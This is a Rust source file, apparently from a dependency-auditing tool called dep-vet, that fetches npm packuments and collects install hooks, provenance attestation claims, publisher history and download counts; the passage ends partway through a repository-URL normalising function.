//! npm registry access: one packument fetch per package, plus a best-effort
//! download count.
//!
//! Base URLs are overridable through `DEPVET_REGISTRY_BASE` and
//! `DEPVET_DOWNLOADS_BASE` so tests (and registry mirrors) never touch the
//! public registry.

use std::collections::BTreeMap;
use std::sync::Arc;

use serde::Deserialize;

use crate::date;
use crate::http::{HttpClient, HttpError};
use crate::model::{Ecosystem, InstallScript, PackageSpec};
use crate::registries::{Route, Router};

const DEFAULT_REGISTRY: &str = "https://registry.npmjs.org";
const DEFAULT_DOWNLOADS: &str = "https://api.npmjs.org/downloads/point";
const INSTALL_HOOKS: [&str; 3] = ["preinstall", "install", "postinstall"];
/// A packument can be 64 MB and a parsed DOM several times that. Limit the
/// whole fetch+parse+attestation-inspect window so 16 workers cannot multiply
/// the largest body by the worker count at once.
const MAX_CONCURRENT_PARSES: usize = 3;

/// Everything dep-vet needs to know about one resolved package version.
#[derive(Debug, Clone)]
pub struct PackageMeta {
    pub name: String,
    pub version: String,
    pub first_published_at: Option<i64>,
    pub published_at: Option<i64>,
    pub maintainers: Vec<String>,
    pub publisher: Option<String>,
    /// False when the ecosystem has no maintainer list we could read.
    pub maintainers_known: bool,
    pub install_scripts: Vec<InstallScript>,
    /// PyPI: only an sdist is published, so installing builds it (PEP 517).
    pub build_from_source: bool,
    pub repository: Option<String>,
    pub deprecated: Option<String>,
    /// Presence of a provenance attestation, never a verification result.
    pub provenance: crate::model::Provenance,
    /// Whether the attestation's subject digest matches the published
    /// tarball integrity. `None` means not checked, never "unverified".
    pub attestation_subject_matches: Option<bool>,
    /// Claims from the SLSA predicate, when one is published. Not verified.
    pub attestation: Option<crate::model::AttestationClaims>,
    pub registry_url: String,
    /// Where a human should look this version up. `None` uses the
    /// ecosystem's default page.
    pub review_url: Option<String>,
    /// Highest published stable version, when the client can tell.
    pub latest_version: Option<String>,
    /// Weekly downloads of the popular name this package resembles, when npm
    /// was asked. Lets the verdict compare the two instead of trusting a seed.
    pub candidate_weekly_downloads: Option<u64>,
    /// The release before the audited one, when the client could tell.
    pub release: ReleaseHistory,
    /// OpenSSF Scorecard for the repository, when deps.dev knows it.
    pub scorecard: Option<crate::scorecard::Scorecard>,
    /// SPDX-normalised license from the registry, when it published one.
    pub license: Option<String>,
    /// For a routed name: whether the same name exists on the public registry.
    pub public: PublicProbe,
    /// True when a configured route selected a private registry for this name,
    /// whether or not its public-confusion probe was enabled.
    pub routed: bool,
}

/// What the public registry says about a privately routed name.
///
/// `NotApplicable` is the normal case (the package is public). `Unchecked`
/// means the probe failed and must never read as "absent". `Known` carries
/// what the public registry actually lists.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub enum PublicProbe {
    #[default]
    NotApplicable,
    Unchecked,
    Known {
        latest: Option<String>,
        versions: Vec<String>,
    },
}

/// What the previous release looked like. Empty means "no history", never
/// "nothing changed": signals must not read silence as agreement.
#[derive(Debug, Clone, Default)]
pub struct ReleaseHistory {
    pub previous_version: Option<String>,
    pub previous_published_at: Option<i64>,
    pub previous_publisher: Option<String>,
    /// Every publisher who released an earlier version, newest activity first,
    /// deduplicated case-insensitively. Capped so a hostile packument cannot
    /// grow it without bound.
    pub publishers: Vec<String>,
    /// When the audited version's publisher last released this package before
    /// this version. `None` means they have not published it before, or the
    /// ecosystem does not expose who published each release.
    pub publisher_last_at: Option<i64>,
    pub previous_install_scripts: Vec<InstallScript>,
    pub previous_dependencies: Vec<String>,
    pub dependencies: Vec<String>,
    /// True when the previous release's shape was actually read. Empty lists
    /// with this false mean "unknown", never "nothing changed".
    pub history_known: bool,
    /// Releases published inside the history window, current one included.
    pub recent_releases: usize,
    /// Previous release's repository, npm only.
    pub previous_repository: Option<String>,
    /// Whether the previous release carried provenance, npm only.
    pub previous_provenance: Option<bool>,
    /// Manifest facts the packument's version document already carried (npm
    /// only). Empty means the registry did not expose them, never "clean".
    pub manifest: crate::model::ManifestMetadata,
}

/// How many distinct publishers are kept. A package with thousands of accounts
/// is not a realistic history; the cap bounds memory on a hostile packument.
pub const MAX_PUBLISHERS: usize = 1_000;

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct PublisherActivity {
    /// Every prior publisher, newest activity first, deduplicated.
    pub names: Vec<String>,
    /// The current publisher's own most recent prior release.
    pub last_at: Option<i64>,
}

/// Publishers across all prior releases, not a recent window, plus when the
/// current publisher last released this package.
pub fn publisher_activity(
    entries: impl IntoIterator<Item = (String, Option<i64>, Option<String>)>,
    current_version: &str,
    current_time: Option<i64>,
    current_publisher: Option<&str>,
) -> PublisherActivity {
    let Some(current_time) = current_time else {
        return PublisherActivity::default();
    };
    let mut entries: Vec<_> = entries
        .into_iter()
        .filter(|(version, time, _)| {
            version != current_version && time.is_some_and(|time| time < current_time)
        })
        .collect();
    entries.sort_by_key(|(_, time, _)| std::cmp::Reverse(*time));

    let last_at = current_publisher.and_then(|current| {
        entries.iter().find_map(|(_, time, publisher)| {
            let publisher = publisher.as_deref()?;
            publisher
                .eq_ignore_ascii_case(current)
                .then_some(*time)
                .flatten()
        })
    });

    let mut names: Vec<String> = Vec::new();
    for (_, _, publisher) in entries {
        let Some(publisher) = publisher else { continue };
        if names.len() >= MAX_PUBLISHERS {
            break;
        }
        if !names
            .iter()
            .any(|known| known.eq_ignore_ascii_case(&publisher))
        {
            names.push(publisher);
        }
    }
    PublisherActivity { names, last_at }
}

/// Releases whose timestamp falls inside the last `days` days.
pub fn count_recent(timestamps: impl Iterator<Item = Option<i64>>, now: i64, days: i64) -> usize {
    let cutoff = now - days * 86_400;
    timestamps
        .flatten()
        .filter(|timestamp| *timestamp >= cutoff && *timestamp <= now)
        .count()
}

#[derive(Debug, thiserror::Error)]
pub enum RegistryError {
    #[error("package '{0}' was not found on npm")]
    PackageNotFound(String),
    #[error(
        "'{version}' of '{package}' was not found on npm; dep-vet takes an exact version or dist-tag, not a range"
    )]
    VersionNotFound { package: String, version: String },
    #[error(
        "'{version}' of '{package}' was not found on npm; registry version keys omit build metadata, try '{suggestion}'"
    )]
    BuildMetadataVersion {
        package: String,
        version: String,
        suggestion: String,
    },
    #[error("npm registry request failed: {0}")]
    Http(String),
    #[error("npm registry sent a response dep-vet could not read: {0}")]
    Decode(String),
}

/// History signals only concern releases this recent; older versions are
/// covered by advisories, and fetching their history would cost requests that
/// change nothing.
pub const HISTORY_WINDOW_DAYS: i64 = 30;

pub struct RegistryClient {
    http: Arc<HttpClient>,
    registry_base: String,
    downloads_base: String,
    /// Private routes for names that must not reach the public registry.
    router: Option<Router>,
    /// True when the default base came from a discovered private mirror rather
    /// than an explicit override: the public download API knows nothing about
    /// those names.
    private_default: bool,
    parse_limit: Arc<ParseLimit>,
}

struct ParseLimit {
    active: std::sync::Mutex<usize>,
    available: std::sync::Condvar,
}

impl ParseLimit {
    fn new() -> Self {
        Self {
            active: std::sync::Mutex::new(0),
            available: std::sync::Condvar::new(),
        }
    }

    fn acquire(&self) -> ParsePermit<'_> {
        let mut active = self
            .active
            .lock()
            .unwrap_or_else(|error| error.into_inner());
        while *active >= MAX_CONCURRENT_PARSES {
            active = self
                .available
                .wait(active)
                .unwrap_or_else(|error| error.into_inner());
        }
        *active += 1;
        ParsePermit { limit: self }
    }
}

struct ParsePermit<'a> {
    limit: &'a ParseLimit,
}

impl Drop for ParsePermit<'_> {
    fn drop(&mut self) {
        let mut active = self
            .limit
            .active
            .lock()
            .unwrap_or_else(|error| error.into_inner());
        *active = active.saturating_sub(1);
        self.limit.available.notify_one();
    }
}

/// Names in first-seen order with duplicates removed.
fn unique_names(names: &[String]) -> Vec<String> {
    let mut seen = std::collections::HashSet::new();
    names
        .iter()
        .filter(|name| seen.insert((*name).clone()))
        .cloned()
        .collect()
}

impl RegistryClient {
    /// `DEPVET_REGISTRY_BASE` wins, then a `.npmrc`-discovered default, then
    /// the public registry. The discovered value only ever applies when no
    /// environment override exists.
    pub fn from_env_with_default(http: Arc<HttpClient>, discovered: Option<String>) -> Self {
        let (registry, private_default) = if crate::settings::get()
            .var_os("DEPVET_REGISTRY_BASE")
            .is_some()
        {
            (
                crate::settings::get()
                    .var("DEPVET_REGISTRY_BASE")
                    .unwrap_or_else(|| DEFAULT_REGISTRY.to_string()),
                false,
            )
        } else {
            match discovered {
                Some(base) => (base, true),
                None => (DEFAULT_REGISTRY.to_string(), false),
            }
        };
        let downloads = crate::settings::get()
            .var("DEPVET_DOWNLOADS_BASE")
            .unwrap_or_else(|| DEFAULT_DOWNLOADS.to_string());
        Self::new(http, registry, downloads).with_private_default(private_default)
    }

    pub fn from_env(http: Arc<HttpClient>) -> Self {
        let registry = crate::settings::get()
            .var("DEPVET_REGISTRY_BASE")
            .unwrap_or_else(|| DEFAULT_REGISTRY.to_string());
        let downloads = crate::settings::get()
            .var("DEPVET_DOWNLOADS_BASE")
            .unwrap_or_else(|| DEFAULT_DOWNLOADS.to_string());
        Self::new(http, registry, downloads)
    }

    pub fn new(
        http: Arc<HttpClient>,
        registry_base: impl Into<String>,
        downloads_base: impl Into<String>,
    ) -> Self {
        Self {
            http,
            registry_base: registry_base.into(),
            downloads_base: downloads_base.into(),
            router: None,
            private_default: false,
            parse_limit: Arc::new(ParseLimit::new()),
        }
    }

    /// Route some names to a private registry. A routed name never falls back
    /// to the public registry: a missing package there is an error, not a
    /// prompt to look elsewhere.
    pub fn with_router(mut self, router: Router) -> Self {
        self.router = Some(router);
        self
    }

    fn route(&self, name: &str) -> Option<&Route> {
        self.router
            .as_ref()
            .and_then(|router| router.route(Ecosystem::Npm, name))
    }

    fn with_private_default(mut self, private_default: bool) -> Self {
        self.private_default = private_default;
        self
    }

    fn base_for(&self, name: &str) -> &str {
        self.route(name)
            .map(|route| route.base.as_str())
            .unwrap_or_else(|| self.registry_base.trim_end_matches('/'))
    }

    pub fn package_url(&self, name: &str) -> String {
        format!("{}/{}", self.base_for(name), encode_name(name))
    }

    /// The token for a routed name, or an error naming the missing variable.
    fn token_for(&self, name: &str) -> Result<Option<String>, RegistryError> {
        match self.route(name) {
            Some(route) => crate::registries::token(route).map_err(RegistryError::Http),
            None => Ok(None),
        }
    }

    pub fn fetch(&self, spec: &PackageSpec) -> Result<PackageMeta, RegistryError> {
        let _permit = self.parse_limit.acquire();
        let url = self.package_url(&spec.name);
        let token = self.token_for(&spec.name)?;
        let body = match self.http.get_with_token(&url, token.as_deref()) {
            Ok(body) => body,
            Err(HttpError::Status {
                status: 404 | 403, ..
            }) => {
                return Err(RegistryError::PackageNotFound(spec.name.clone()));
            }
            Err(error) => return Err(RegistryError::Http(error.to_string())),
        };
        let mut meta = parse_packument(spec, &body, &url, Some(&self.http))?;
        // A routed name that also exists publicly is the dependency-confusion
        // setup: the public copy is what an unpinned resolver would install.
        if let Some(route) = self.route(&spec.name) {
            meta.routed = true;
            if route.probe_public {
                meta.public = self.probe_public_name(&spec.name);
            }
        }
        Ok(meta)
    }

    /// One public-registry lookup for a routed name. A 404 is an answer (the
    /// name is free); anything else that fails is `Unchecked`, never "absent".
    fn probe_public_name(&self, name: &str) -> PublicProbe {
        // The probe asks the public registry, never the configured base: a
        // repository-supplied default registry could otherwise answer 404 and
        // silence the finding. It is deliberately uncached.
        let url = format!(
            "{}/{}",
            crate::registries::public_registry_base().trim_end_matches('/'),
            encode_name(name)
        );
        match self.http.get_uncached(&url) {
            Ok(body) => match serde_json::from_str::<Packument>(&body) {
                Ok(packument) => PublicProbe::Known {
                    latest: packument.dist_tags.get("latest").cloned(),
                    versions: packument.versions.keys().cloned().collect(),
                },
                Err(_) => PublicProbe::Unchecked,
            },
            Err(HttpError::Status { status: 404, .. }) => PublicProbe::Known {
                latest: None,
                versions: Vec::new(),
            },
            Err(_) => PublicProbe::Unchecked,
        }
    }

    /// The version and dependency maps `plan` needs, without parsing a
    /// report. The packument is the same document `fetch` reads, so the cache
    /// and retry policy apply unchanged.
    pub fn plan_packument(&self, name: &str) -> Result<PlanPackument, RegistryError> {
        let url = self.package_url(name);
        let token = self.token_for(name)?;
        let body = match self.http.get_with_token(&url, token.as_deref()) {
            Ok(body) => body,
            Err(HttpError::Status {
                status: 404 | 403, ..
            }) => return Err(RegistryError::PackageNotFound(name.to_string())),
            Err(error) => return Err(RegistryError::Http(error.to_string())),
        };
        let packument: Packument = serde_json::from_str(&body)
            .map_err(|error| RegistryError::Decode(format!("{url}: {error}")))?;
        Ok(PlanPackument {
            dist_tags: packument.dist_tags,
            versions: packument
                .versions
                .into_iter()
                .map(|(version, doc)| {
                    (
                        version,
                        PlanVersion {
                            dependencies: doc.dependencies,
                            optional_dependencies: doc.optional_dependencies,
                            peer_dependencies: doc.peer_dependencies,
                        },
                    )
                })
                .collect(),
        })
    }

    /// Best effort: download counts are a nice-to-have, never a reason to fail.
    pub fn weekly_downloads(&self, name: &str) -> Option<u64> {
        let names = [name.to_string()];
        self.weekly_downloads_many(&names).remove(name)
    }

    /// Weekly downloads for many packages. The endpoint takes up to 128
    /// comma-separated names; names absent from a response are absent here.
    pub fn weekly_downloads_many(
        &self,
        names: &[String],
    ) -> std::collections::HashMap<String, u64> {
        // A tree pins several versions of the same package; one count answers
        // all of them, and the bulk endpoint charges per name. A routed name,
        // or any name while the default registry is a private mirror, is not
        // on the public registry: asking would leak the name.
        if self.private_default {
            return std::collections::HashMap::new();
        }
        let names: Vec<String> = unique_names(names)
            .into_iter()
            .filter(|name| self.route(name).is_none())
            .collect();
        let mut downloads = std::collections::HashMap::new();
        // npm's bulk endpoint rejects scoped packages ("not currently
        // supported in bulk lookups"), so those go one at a time.
        let bulk: Vec<String> = names
            .iter()
            .filter(|name| !is_scoped(name))
            .cloned()
            .collect();
        // Bulk chunks are independent too. Running them serially was a second
        // serial pre-phase in front of the per-package pool.
        let chunks: Vec<&[String]> = bulk.chunks(MAX_DOWNLOAD_NAMES).collect();
        const BULK_CONCURRENCY: usize = 4;
        if !chunks.is_empty() {
            let results = crate::pool::run(
                chunks.len(),
                BULK_CONCURRENCY.min(chunks.len()),
                |index| self.download_chunk(chunks[index]),
                || {},
            );
            for result in results.into_iter().flatten() {
                downloads.extend(result);
            }
        }
        // Scoped names cannot ride the bulk endpoint, and fetching them one by
        // one was 52 sequential round trips on a real lockfile. They are still
        // independent requests, so a small pool is enough.
        let scoped: Vec<&String> = names.iter().filter(|name| is_scoped(name)).collect();
        const SCOPED_CONCURRENCY: usize = 6;
        if !scoped.is_empty() {
            let results = crate::pool::run(
                scoped.len(),
                SCOPED_CONCURRENCY.min(scoped.len()),
                |index| {
                    let mut single = std::collections::HashMap::new();
                    single.extend(self.download_chunk(std::slice::from_ref(scoped[index])));
                    single
                },
                || {},
            );
            for result in results.into_iter().flatten() {
                downloads.extend(result);
            }
        }
        downloads
    }

    fn download_chunk(&self, names: &[String]) -> std::collections::HashMap<String, u64> {
        let url = format!(
            "{}/{}",
            self.downloads_base.trim_end_matches('/'),
            downloads_path(names)
        );
        match self.http.get(&url) {
            Ok(body) => parse_downloads(&body, names),
            Err(_) => std::collections::HashMap::new(),
        }
    }
}

/// The most recently published version strictly older than the audited one.
/// Timestamps decide, never list order: registries do not promise ordering, and
/// a backport can be published after a major.
pub fn previous_release(
    versions: &[(&str, Option<i64>)],
    current_version: &str,
    current_time: Option<i64>,
) -> Option<(String, i64)> {
    let current = current_time?;
    versions
        .iter()
        .filter(|(version, _)| *version != current_version)
        .filter_map(|(version, time)| time.map(|time| (*version, time)))
        .filter(|(_, time)| *time < current)
        .max_by_key(|(_, time)| *time)
        .map(|(version, time)| (version.to_string(), time))
}

/// Scoped names travel as one path segment: `@scope%2Fname`.
fn encode_name(name: &str) -> String {
    name.replace('/', "%2F")
}

/// The npm downloads API accepts at most 128 names per request, and none of
/// them may be scoped.
pub const MAX_DOWNLOAD_NAMES: usize = 128;

fn is_scoped(name: &str) -> bool {
    name.starts_with('@')
}

/// npm answers a bare `{downloads}` object for one name and a map keyed by
/// package for several; accept both.
fn parse_downloads(body: &str, requested: &[String]) -> std::collections::HashMap<String, u64> {
    let mut downloads = std::collections::HashMap::new();
    let Ok(value) = serde_json::from_str::<serde_json::Value>(body) else {
        return downloads;
    };
    if let Some(count) = value.get("downloads").and_then(serde_json::Value::as_u64) {
        if let Some(name) = requested.first() {
            downloads.insert(name.clone(), count);
        }
        return downloads;
    }
    if let Some(rows) = value.as_object() {
        for (name, row) in rows {
            if let Some(count) = row.get("downloads").and_then(serde_json::Value::as_u64) {
                downloads.insert(name.clone(), count);
            }
        }
    }
    downloads
}

fn downloads_path(names: &[String]) -> String {
    let joined = names
        .iter()
        .map(|name| encode_name(name))
        .collect::<Vec<_>>()
        .join(",");
    format!("last-week/{joined}")
}

#[derive(Debug, Deserialize)]
struct Packument {
    #[serde(default)]
    name: Option<String>,
    #[serde(default)]
    maintainers: Vec<User>,
    #[serde(default)]
    time: BTreeMap<String, String>,
    #[serde(rename = "dist-tags", default)]
    dist_tags: BTreeMap<String, String>,
    #[serde(default)]
    versions: BTreeMap<String, VersionDoc>,
    #[serde(default)]
    repository: Option<RepoField>,
}

fn has_attestation(doc: &VersionDoc) -> bool {
    doc.dist
        .as_ref()
        .and_then(|dist| dist.attestations.as_ref())
        .is_some_and(|attestations| {
            attestations.provenance.is_some()
                || attestations
                    .url
                    .as_deref()
                    .is_some_and(|url| !url.is_empty())
        })
}

/// What we could read from a release's attestation endpoint.
#[derive(Debug, Default)]
struct AttestationInspection {
    /// Whether the subject digest matches the tarball integrity.
    subject_matches: Option<bool>,
    /// SLSA predicate claims; every field is a claim, not a verification.
    claims: Option<crate::model::AttestationClaims>,
}

/// Read the attestation once: the subject digest for the consistency check and
/// the SLSA predicate for claimed builder and source. A failed fetch leaves
/// both unknown, never "clean".
fn inspect_attestations(
    http: Option<&crate::http::HttpClient>,
    attestations: Option<&Attestations>,
    dist: Option<&Dist>,
) -> AttestationInspection {
    let Some(http) = http else {
        return AttestationInspection::default();
    };
    let Some(url) = attestations.and_then(|attestations| attestations.url.as_deref()) else {
        return AttestationInspection::default();
    };
    // The URL is registry-controlled. Fetch it only through the same policy as
    // an archive: https, npm's own host (or a gated override), no userinfo,
    // and redirects checked hop by hop.
    let Ok(body) = http.get_trusted(crate::model::Ecosystem::Npm, url) else {
        return AttestationInspection::default();
    };
    let expected = dist
        .and_then(|dist| dist.integrity.as_deref())
        .and_then(|integrity| integrity.strip_prefix("sha512-"))
        .and_then(sha512_base64_to_hex);
    parse_attestation_document(&body, expected.as_deref())
}

fn sha512_base64_to_hex(value: &str) -> Option<String> {
    use base64::Engine as _;
    let bytes = base64::engine::general_purpose::STANDARD
        .decode(value.trim())
        .ok()?;
    if bytes.len() != 64 {
        return None;
    }
    Some(bytes.iter().map(|byte| format!("{byte:02x}")).collect())
}

fn parse_attestation_document(body: &str, expected_hex: Option<&str>) -> AttestationInspection {
    use base64::Engine as _;
    let mut inspection = AttestationInspection::default();
    let Ok(doc) = serde_json::from_str::<serde_json::Value>(body) else {
        return inspection;
    };
    let Some(bundles) = doc.get("attestations").and_then(|value| value.as_array()) else {
        return inspection;
    };
    let mut saw_subject = false;
    let mut matched = false;
    for attestation in bundles {
        let Some(payload) = attestation
            .get("bundle")
            .and_then(|bundle| bundle.get("dsseEnvelope"))
            .and_then(|envelope| envelope.get("payload"))
            .and_then(|payload| payload.as_str())
        else {
            continue;
        };
        let Ok(decoded) = base64::engine::general_purpose::STANDARD.decode(payload.trim()) else {
            continue;
        };
        let Ok(statement) = serde_json::from_slice::<serde_json::Value>(&decoded) else {
            continue;
        };
        if let Some(subjects) = statement.get("subject").and_then(|value| value.as_array()) {
            for subject in subjects {
                let Some(digest) = subject
                    .get("digest")
                    .and_then(|digest| digest.get("sha512"))
                    .and_then(|digest| digest.as_str())
                else {
                    continue;
                };
                saw_subject = true;
                if expected_hex.is_some_and(|expected| digest.eq_ignore_ascii_case(expected)) {
                    matched = true;
                }
            }
        }
        if inspection.claims.is_none() {
            inspection.claims = slsa_claims(&statement);
        }
    }
    // Without a published digest there is nothing to compare against: that is
    // "not checked", never a pass.
    if expected_hex.is_some() && saw_subject {
        inspection.subject_matches = Some(matched);
    }
    inspection
}

/// SLSA v1 claims. A statement without a `buildDefinition` is not provenance,
/// so it produces no claims rather than empty ones.
fn slsa_claims(statement: &serde_json::Value) -> Option<crate::model::AttestationClaims> {
    let predicate = statement.get("predicate")?;
    let definition = predicate.get("buildDefinition")?;
    let workflow = definition
        .get("externalParameters")
        .and_then(|value| value.get("workflow"));
    let claims = crate::model::AttestationClaims {
        build_type: string_at(definition, &["buildType"]),
        builder: string_at(predicate, &["runDetails", "builder", "id"]),
        source_repository: workflow
            .and_then(|workflow| string_at(workflow, &["repository"]))
            .map(|repository| normalize_repository(&repository)),
        source_commit: definition
            .get("resolvedDependencies")
            .and_then(|value| value.as_array())
            .into_iter()
            .flatten()
            .find_map(|dependency| string_at(dependency, &["digest", "gitCommit"])),
        workflow: workflow.and_then(|workflow| string_at(workflow, &["path"])),
        invocation: string_at(predicate, &["runDetails", "metadata", "invocationId"]),
    };
    claims.has_any().then_some(claims)
}

fn string_at(value: &serde_json::Value, path: &[&str]) -> Option<String> {
    let mut current = value;
    for key in path {
        current = current.get(key)?;
    }
    current.as_str().map(str::to_string)
}

fn install_scripts(doc: &VersionDoc) -> Vec<InstallScript> {
    doc.scripts
        .iter()
        .filter(|(hook, _)| INSTALL_HOOKS.contains(&hook.as_str()))
        .filter_map(|(name, command)| {
            Some(InstallScript {
                name: name.clone(),
                command: command.as_str()?.to_string(),
            })
        })
        .collect()
}

#[derive(Debug, Deserialize)]
struct Dist {
    #[serde(default)]
    attestations: Option<Attestations>,
    /// `sha512-<base64>` of the tarball.
    #[serde(default)]
    integrity: Option<String>,
}

#[derive(Debug, Deserialize)]
struct Attestations {
    /// Attestation endpoint, e.g. `.../attestations/vite@8.3.8`.
    #[serde(default)]
    url: Option<String>,
    /// SLSA predicate metadata; present only when the publisher used provenance.
    #[serde(default)]
    provenance: Option<serde_json::Value>,
}

#[derive(Debug, Deserialize)]
struct VersionDoc {
    #[serde(default)]
    dist: Option<Dist>,
    /// Old packages occasionally publish a non-string where npm expects a
    /// command; only string hooks are scripts.
    #[serde(default)]
    scripts: BTreeMap<String, serde_json::Value>,
    #[serde(default)]
    dependencies: BTreeMap<String, String>,
    #[serde(default, rename = "optionalDependencies")]
    optional_dependencies: BTreeMap<String, String>,
    #[serde(default, rename = "peerDependencies")]
    peer_dependencies: BTreeMap<String, String>,
    #[serde(default)]
    deprecated: Option<serde_json::Value>,
    #[serde(default)]
    repository: Option<RepoField>,
    #[serde(rename = "_npmUser", default)]
    npm_user: Option<User>,
    #[serde(default)]
    license: Option<serde_json::Value>,
    #[serde(default)]
    name: Option<String>,
    #[serde(default)]
    version: Option<String>,
    /// npm sets this when the published tarball bundles an npm-shrinkwrap.json.
    #[serde(default, rename = "_hasShrinkwrap")]
    has_shrinkwrap: bool,
}

/// Version and dependency information from one packument, for `plan`.
#[derive(Debug, Clone)]
pub struct PlanPackument {
    pub dist_tags: BTreeMap<String, String>,
    pub versions: BTreeMap<String, PlanVersion>,
}

#[derive(Debug, Clone, Default)]
pub struct PlanVersion {
    pub dependencies: BTreeMap<String, String>,
    pub optional_dependencies: BTreeMap<String, String>,
    pub peer_dependencies: BTreeMap<String, String>,
}

#[derive(Debug, Deserialize)]
struct User {
    #[serde(default)]
    name: Option<String>,
}

#[derive(Debug, Deserialize)]
#[serde(untagged)]
enum RepoField {
    Url(String),
    Object {
        #[serde(default)]
        url: Option<String>,
    },
    /// Old packuments occasionally carry a list of repository objects.
    List(Vec<RepoField>),
}

pub(crate) fn parse_packument(
    spec: &PackageSpec,
    body: &str,
    url: &str,
    http: Option<&crate::http::HttpClient>,
) -> Result<PackageMeta, RegistryError> {
    let packument: Packument = serde_json::from_str(body)
        .map_err(|error| RegistryError::Decode(format!("{url}: {error}")))?;

    let version = match &spec.version {
        Some(requested) if packument.versions.contains_key(requested) => requested.clone(),
        Some(requested) => match packument.dist_tags.get(requested) {
            Some(tagged) => tagged.clone(),
            None => return Err(version_not_found(&spec.name, requested)),
        },
        None => packument.dist_tags.get("latest").cloned().ok_or_else(|| {
            RegistryError::VersionNotFound {
                package: spec.name.clone(),
                version: "latest".to_string(),
            }
        })?,
    };

    let doc = packument.versions.get(&version).ok_or_else(|| {
        RegistryError::Decode(format!("{url}: dist-tag '{version}' has no version entry"))
    })?;

    let provenance = match doc
        .dist
        .as_ref()
        .and_then(|dist| dist.attestations.as_ref())
    {
        Some(attestations)
            if attestations.provenance.is_some()
                || attestations
                    .url
                    .as_deref()
                    .is_some_and(|url| !url.is_empty()) =>
        {
            crate::model::Provenance::Present
        }
        _ => crate::model::Provenance::Missing,
    };
    let inspection = inspect_attestations(
        http,
        doc.dist
            .as_ref()
            .and_then(|dist| dist.attestations.as_ref()),
        doc.dist.as_ref(),
    );
    let hooks = install_scripts(doc);

    let repository = doc
        .repository
        .as_ref()
        .or(packument.repository.as_ref())
        .and_then(repo_url)
        .map(|url| normalize_repository(&url));

    let published_at = packument
        .time
        .get(&version)
        .and_then(|raw| date::parse_timestamp(raw));
    let latest_version = packument.dist_tags.get("latest").cloned();
    let previous = {
        let entries: Vec<(&str, Option<i64>)> = packument
            .time
            .iter()
            .filter(|(key, _)| !matches!(key.as_str(), "created" | "modified"))
            .map(|(key, raw)| (key.as_str(), date::parse_timestamp(raw)))
            .collect();
        previous_release(&entries, &version, published_at)
    };

    let recent_releases = count_recent(
        packument
            .time
            .iter()
            .filter(|(key, _)| !matches!(key.as_str(), "created" | "modified"))
            .map(|(_, raw)| date::parse_timestamp(raw)),
        crate::cache::now_seconds(),
        HISTORY_WINDOW_DAYS,
    );
    let previous_version = previous.as_ref().map(|(version, _)| version.clone());
    let previous_time = previous.as_ref().map(|(_, time)| *time);
    let previous_doc = previous_version
        .as_ref()
        .and_then(|version| packument.versions.get(version));
    let publisher = doc.npm_user.as_ref().and_then(|user| user.name.clone());
    let published_name = packument.name.as_deref().unwrap_or(&spec.name);
    let manifest = crate::model::ManifestMetadata {
        dependency_specs: dependency_specs(doc),
        shrinkwrap: doc.has_shrinkwrap,
        // npm compares names case-insensitively.
        manifest_name: doc
            .name
            .clone()
            .filter(|name| !name.is_empty() && !name.eq_ignore_ascii_case(published_name)),
        manifest_version: doc.version.clone().filter(|declared| declared != &version),
    };
    let activity = publisher_activity(
        packument
            .time
            .iter()
            .filter(|(key, _)| !matches!(key.as_str(), "created" | "modified"))
            .filter_map(|(key, raw)| {
                let doc = packument.versions.get(key)?;
                Some((
                    key.clone(),
                    date::parse_timestamp(raw),
                    doc.npm_user.as_ref().and_then(|user| user.name.clone()),
                ))
            }),
        &version,
        published_at,
        publisher.as_deref(),
    );

    Ok(PackageMeta {
        public: Default::default(),
        routed: false,
        name: packument.name.unwrap_or_else(|| spec.name.clone()),
        version,
        first_published_at: packument
            .time
            .get("created")
            .and_then(|raw| date::parse_timestamp(raw)),
        published_at,
        maintainers: packument
            .maintainers
            .iter()
            .filter_map(|user| user.name.clone())
            .collect(),
        publisher,
        maintainers_known: true,
        install_scripts: hooks,
        build_from_source: false,
        repository,
        deprecated: normalize_deprecated(doc.deprecated.clone()),
        provenance,
        attestation_subject_matches: inspection.subject_matches,
        attestation: inspection.claims,
        registry_url: url.to_string(),
        review_url: None,
        latest_version,
        candidate_weekly_downloads: None,
        release: ReleaseHistory {
            previous_version,
            previous_published_at: previous_time,
            previous_publisher: previous_doc
                .and_then(|doc| doc.npm_user.as_ref())
                .and_then(|user| user.name.clone()),
            publishers: activity.names,
            publisher_last_at: activity.last_at,
            previous_install_scripts: previous_doc.map(install_scripts).unwrap_or_default(),
            previous_dependencies: previous_doc
                .map(|doc| doc.dependencies.keys().cloned().collect())
                .unwrap_or_default(),
            dependencies: doc.dependencies.keys().cloned().collect(),
            history_known: previous_doc.is_some(),
            recent_releases,
            previous_repository: previous_doc
                .and_then(|doc| doc.repository.as_ref())
                .and_then(repo_url)
                .map(|url| normalize_repository(&url)),
            previous_provenance: previous_doc.map(has_attestation),
            manifest,
        },

        scorecard: None,
        license: doc.license.as_ref().and_then(crate::license::from_json),
    })
}

/// Every dependency spec the version declares, from all three maps, sorted and
/// deduplicated. Names alone are not enough: a spec can be a git URL, an HTTP
/// tarball, a wildcard, or a dist-tag, and each of those installs something
/// the registry did not vet.
fn dependency_specs(doc: &VersionDoc) -> Vec<String> {
    let mut specs: Vec<String> = doc
        .dependencies
        .values()
        .chain(doc.optional_dependencies.values())
        .chain(doc.peer_dependencies.values())
        .cloned()
        .collect();
    specs.sort();
    specs.dedup();
    specs
}

fn version_not_found(package: &str, requested: &str) -> RegistryError {
    match requested.split_once('+') {
        Some((base, _)) => RegistryError::BuildMetadataVersion {
            package: package.to_string(),
            version: requested.to_string(),
            suggestion: base.to_string(),
        },
        None => RegistryError::VersionNotFound {
            package: package.to_string(),
            version: requested.to_string(),
        },
    }
}

fn repo_url(field: &RepoField) -> Option<String> {
    match field {
        RepoField::Url(url) => Some(url.clone()),
        RepoField::Object { url } => url.clone(),
        RepoField::List(fields) => fields.iter().find_map(repo_url),
    }
}

fn normalize_deprecated(value: Option<serde_json::Value>) -> Option<String> {
    match value? {
        serde_json::Value::String(message) if !message.trim().is_empty() => Some(message),
        serde_json::Value::String(_) | serde_json::Value::Bool(true) => {
            Some("deprecated by the publisher".to_string())
        }
        _ => None,
    }
}

/// Turns shorthand and `git+` URLs into something a human can click.
pub(crate) fn normalize_repository(raw: &str) -> String {
    let trimmed = raw.trim().trim_start_matches("git+");
    if let Some(rest) = trimmed.strip_prefix("github:") {
        return format!("https://github.com/{rest}");
    }
    if let Some(rest) = trimmed.strip_prefix("gitlab:") {
        return format!("https://gitlab.com/{rest}");
    }
